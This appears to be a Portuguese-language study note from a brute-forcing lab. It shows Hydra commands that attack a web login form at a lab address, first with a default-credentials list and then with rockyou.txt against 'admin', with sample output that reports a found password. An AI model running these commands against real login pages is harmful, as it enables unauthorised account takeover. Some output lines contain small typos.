# Login Form Attacks

Tags: Web Forms Brute Forcing
Página: 7

### Ataques ao Formulário de Login com Credenciais Padrão e Força Bruta

Quando não temos informações sobre os nomes de usuário ou senhas existentes, uma abordagem prática é usar credenciais padrão e, se necessário, realizar um ataque de força bruta com uma lista de senhas.

### 1. **Testando Credenciais Padrão**

Vamos usar a lista de credenciais padrão `ftp-betterdefaultpasslist.txt` para verificar se alguma dessas credenciais padrão pode ser usada para acessar a aplicação web.

**Comando Hydra para Credenciais Padrão:**

```bash
hydra -C /opt/useful/SecLists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt 178.35.49.134 -s 32901 http-post-form "/login.php:username=^USER^&password=^PASS^:F=<form name='login'"
```

**Saída Esperada:**

```
Hydra v9.1 (c) d020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

[DATA] max 16 tasks per 1 server, overall 16 tasks, 66 login tries, ~5 tries per task
[DATA] attacking http-post-form://178.35.49.134:32901/login.php:username=^USER^&password=^PASS^:F=<form name='login'
1 of 1 target completed, 0 valid password found
```

Neste caso, não conseguimos identificar credenciais válidas usando as credenciais padrão, mas o teste foi rápido e nos ajudou a descartar essa possibilidade.

### 2. **Força Bruta com Palavra-Passe**

Como o ataque com credenciais padrão não foi bem-sucedido, podemos tentar um ataque de força bruta com uma lista de senhas, usando um nome de usuário conhecido, como `admin`.

**Comando Hydra para Força Bruta com Palavra-Passe:**

```bash
hydra -l admin -P /opt/useful/SecLists/Passwords/Leaked-Databases/rockyou.txt -f 178.35.49.134 -s 32901 http-post-form "/login.php:username=^USER^&password=^PASS^:F=<form name='login'"
```

**Saída Esperada:**

```
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

[WARNING] Restorefile (ignored ...) from a previous session found, to prevent overwriting, ./hydra.restore
[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344398 login tries (l:1/p:14344398), ~896525 tries per task
[DATA] attacking http-post-form://178.35.49.134:32901/login.php:username=^USER^&password=^PASS^:F=<form name='login'

[PORT][http-post-form] host: 178.35.49.134   login: admin   password: password123
[STATUS] attack finished for 178.35.49.134 (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

Neste caso, conseguimos encontrar um par de credenciais válidas: `admin:password123`. Agora, você pode tentar essas credenciais para acessar a aplicação web:

![Untitled](../../../../../../../../attachments/862fbfaa-91ef-43e8-9c22-e6238ffaa27d/Untitled.png)

**URL de Login:**

Se você encontrar outras credenciais válidas ou tiver outros cenários a testar, basta ajustar os parâmetros conforme necessário.